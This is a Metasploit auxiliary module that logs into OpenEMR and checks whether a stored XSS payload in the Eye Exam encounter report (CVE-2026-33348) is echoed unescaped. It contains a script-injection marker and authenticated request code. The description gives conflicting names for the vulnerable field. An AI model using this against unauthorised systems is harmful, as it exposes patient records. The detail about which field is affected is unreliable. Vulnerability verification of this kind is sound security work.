##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Eye Exam (eye_mag) Encounter Report Stored XSS',
        'Description' => %q{
          Stored XSS (CWE-79) in the OpenEMR Eye Exam (eye_mag) form prior to 8.0.0.1. The form's
          report renderer interface/forms/eye_mag/report.php narrative() echoes the stored HPI1
          field with a raw `echo $HPI1;` (no text()/htmlspecialchars escaping). The eye-exam HPI is
          operator/clinician-entered and persisted across the form_eye_* tables, then rendered into
          the patient's encounter summary through interface/patient_file/report/custom_report.php,
          so a payload stored in the chronic-problem list executes in the browser of any
          staff member who views that patient's report. This module authenticates, binds the session
          to the target patient, renders the custom report for the target encounter, and confirms the
          stored payload is reflected verbatim (unescaped) into the HTML. Read-only: it only reads a
          pre-seeded throwaway eye-exam fixture.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33348']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient id the seeded eye-exam fixture belongs to', 1001]),
        OptString.new('FORMKEY', [true, 'custom_report form key formdir_formid (e.g. eye_mag_990001)', '']),
        OptInt.new('ENCOUNTER', [true, 'Encounter id of the seeded eye-exam form', 1]),
        OptString.new('MARKER', [true, 'The stored breakout marker to confirm', '<script>AMNDR33348()</script>'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    # bind the session to the patient (globals.php sets $pid from session)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] }
    )

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'report', 'custom_report.php'),
      'cookie' => cookie,
      'vars_post' => { datastore['FORMKEY'] => datastore['ENCOUNTER'].to_s }
    )
    unless res
      print_error('No response from custom_report.php')
      return
    end

    body = res.body.to_s
    marker = datastore['MARKER']
    raw = body.include?(marker)
    encoded = body.include?(marker.gsub('<', '&lt;').gsub('>', '&gt;')) && !raw

    print_status("POST custom_report.php (pid=#{datastore['PID']}, #{datastore['FORMKEY']}=#{datastore['ENCOUNTER']}) -> HTTP #{res.code}, len=#{body.length}")
    print_status("stored CHRONIC payload reflected verbatim (unescaped)=#{raw}")

    if raw
      print_good('CVE-2026-33348 confirmed - the stored eye-exam chronic-problem field is echoed raw into the ' \
                 'encounter report (no htmlspecialchars). Stored XSS in the patient summary.')
      if (i = body.index(marker))
        print_line(body[[i - 40, 0].max, 100])
      end
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'eye_mag report.php CHRONIC2/CHRONIC3 stored XSS')
    else
      print_error("Not confirmed (marker not reflected raw#{encoded ? ' - it was entity-encoded (patched)' : ''})")
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
